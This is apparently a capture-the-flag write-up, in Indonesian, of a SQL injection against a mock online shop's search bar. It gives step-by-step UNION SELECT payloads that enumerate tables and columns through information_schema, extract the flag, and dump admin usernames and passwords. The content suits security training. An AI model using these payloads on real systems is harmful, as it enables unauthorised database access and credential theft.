# Etalase

## Tujuan
ADRIELGEAR baru membuka toko online. Kursi, meja, keyboard, mouse, semuanya ada fotonya dan semuanya bisa dicari. Tetapi developernya mengatakan katalognya dikejar deadline, dan yang dikejar deadline biasanya menyusun pertanyaan ke database apa adanya. Yang kamu cari tidak dijual di etalase. Dia ada di rak yang sama dengan katalognya, cuma tidak pernah diniatkan buat dilihat pembeli.

## Langkah

1. kita cek di search bar , apakah benar ada kerentanan atau tidak dengan kita memberikan input ' . Terbukti , website langsung memberikan output
```bash
Warning: mysqli_query(): Query failed: You have an error in your SQL syntax; 
check the manual that corresponds to your MariaDB server version for the right syntax to use 
near '' ORDER BY featured DESC, 
rating DESC' at line 1 in /var/www/html/search.php on line 25

```
Yang artinya bahwa website ini rentan terhadap sql injection dan website ini menggunakan MariaDB sebagai database nya

2. Setelah dikonfirmasi bahwa rentan terhadap SQLi. Maka kita harus cari kolom nya dengan `' order by .. -- -`, Lalu bagian `..` ini kita isi dengan 10. Kita cek, ternyata aman, kita coba 15. Sudah Error. Berarti Kolomnya lebih dari 10 dan kurang dari 15. kita coba 13. Ternyata masih error. Kita coba 12. Dan boom. Tidak error. berarti kolom yang dimiliki oleh table ini.

```bash
' order by 12 -- -
```
3. setelah itu, kita menggunakan union select untuk membuka semuanya
```bash
' union select 1,2,3,4,5,6,7,8,9,10,11,12 -- -
```
dan bisa di cek di paling Bawah. ada card product. dan disitu terbukti bahwa 

2 = Nama product

9 = Jumlah Rating

4 = Harga Diskon

5 = Harga Asli

Maka kita akan menggunakan 2 karena pasti dia menggunakan format string / teks. Bukan nomor/integer

4. Lalu kita akan mencari semua table / tabel yang dibuat oleh developer web ini, dengan mengubah sedikit payloadnya. 2 diganti dengan table name, lalu kita tambahkan di paling akhir yaitu information_schema.tables where table_schema=database() untuk mencari semua tables di database buatan developer web
```bash
' union select 1,table_name,3,4,5,6,7,8,9,10,11,12 from information_schema.tables where table_schema=database() -- -
```

5. Disini ada banyak sekali tabel buatan si developer. Yang mencurigakan ada 2 . `admin_users` dan `internal_records`. Aku akan coba masuk ke internal_records terlebih dahulu. 

Kita akan mencari nama kolom di tabel `internal_records`. Masih dengan payload sebelumnya tapi dengan sedikit modifikasi. 
- `table_name` diganti dengan `column_name`
- `information_schema.tables` diganti dengan `information_schema.columns`
- dan yang terakhir. `where table_schema=database()` kita tambahkan `and table_name='internal_records'` untuk kunci pencarian table nya internal_records
```bash
' union select 1,column_name,3,4,5,6,7,8,9,10,11,12 from information_schema.columns where table_schema=database() and table_name='internal_records'-- -
```
6. Setelah muncul semua kolom dari internal_records. Kita cek . Flag kemungkinan berada di kolom Bernama content. Kita langsung masukkan payload. seperti ini 

```bash
' union select 1,content,3,4,5,6,7,8,9,10,11,12 from internal_records -- -
```

7. Flag ditemukan

=============================

Tambahanku , jika mau cek `admin_users`

8. kita sedikit ubah , dengan table_name nya jadi `admin_users`
```bash
' union select 1,column_name,3,4,5,6,7,8,9,10,11,12 from information_schema.columns where table_schema=database() and table_name='admin_users'-- -
```
9. disitu terdapat username dan password. kita bisa ambil 2 itu di kolom ke-2 dengan `concat`
```bash
' union select 1,concat(username, ' - ', password),3,4,5,6,7,8,9,10,11,12 from admin_users -- -
```
10. Password admin terbuka!


Yang kupelajari
- Penggunaan order by angka ini untuk cepat mencari kolom . dengan `' Order By .. -- -`
- penggunaan concat untuk menggabungkan 2 kolom menjadi di satu kolom : `concat(username, ' - ', password)`
